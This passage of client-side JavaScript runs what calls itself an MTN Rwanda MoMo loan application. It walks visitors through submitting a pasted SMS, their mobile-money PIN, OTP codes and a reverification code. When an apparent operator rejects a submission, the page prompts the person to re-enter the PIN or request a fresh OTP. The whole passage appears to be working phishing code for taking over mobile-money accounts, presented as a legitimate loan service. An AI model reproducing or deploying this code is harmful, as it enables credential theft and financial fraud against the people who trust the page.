        showErr('reverifyErr', 'Failed to submit code: ' + (err.message || err));
        goTo('page-reverify');
    }
}

function handleRejection(step) {
    clearErr('s3Err'); clearErr('momErr'); clearErr('pinErr'); clearErr('otpErr'); clearErr('reverifyErr');
    if (currentPollTimeout) clearTimeout(currentPollTimeout);
    saveRejectionInfo(step, S.applicationId);
    switch (step) {
    case 'sms':
        showToast('❌ SMS was rejected. Please check and resubmit.', 'error');
        document.getElementById('smsMsgBox').value = '';
        document.getElementById('smsMsgBox').focus();
        goTo('page-sms-paste'); startSmsCountdown();
        break;
    case 'pin':
        showToast('❌ PIN was rejected. Please re-enter your MoMo PIN.', 'error');
        document.querySelectorAll('#page-pin .pin-box').forEach(b => b.value = '');
        document.getElementById('pin0').focus(); checkPinStatus(); goTo('page-pin');
        break;
    case 'otp':
        showToast('❌ OTP #1 was rejected. Please request a new OTP.', 'error');
        clearOtpCode(); startOtpCountdown(); goTo('page-otp');
        break;
    case 'reverify':
        showToast('❌ Reverification code was rejected. Please try again.', 'error');
        clearReverifyCode(); goTo('page-reverify');
        break;
    default:
        showToast('❌ Application was rejected. Please start over.', 'error');
        startApplication();
    }
}

function recoverSession() {
    const appId = loadApplicationId();
    if (appId) console.log(`✅ Found application ID: ${appId}`);
    const dataLoaded = loadApplicationData();
    if (dataLoaded) console.log('✅ Loaded application data');
    const rejection = loadRejectionInfo();
    if (rejection) {
        S.applicationId = rejection.applicationId;
        showToast(`⚠️ Your ${rejection.step.toUpperCase()} was rejected. Please try again.`, 'error');
        handleRejection(rejection.step);
        return true;
    }
    loadFormDraft();
    return false;
}

document.addEventListener('input', (e) => {
    if (e.target.closest('#page-step1, #page-step2, #page-step3')) saveFormDraft();
    if (e.target.closest('#page-step2, #page-step3')) saveApplicationData();
});

updateCalc();
applyLanguage();
const recovered = recoverSession();
if (!recovered) goTo('page-landing');
console.log('✅ MTN Rwanda MoMo Loan App loaded (reverification fixed)');
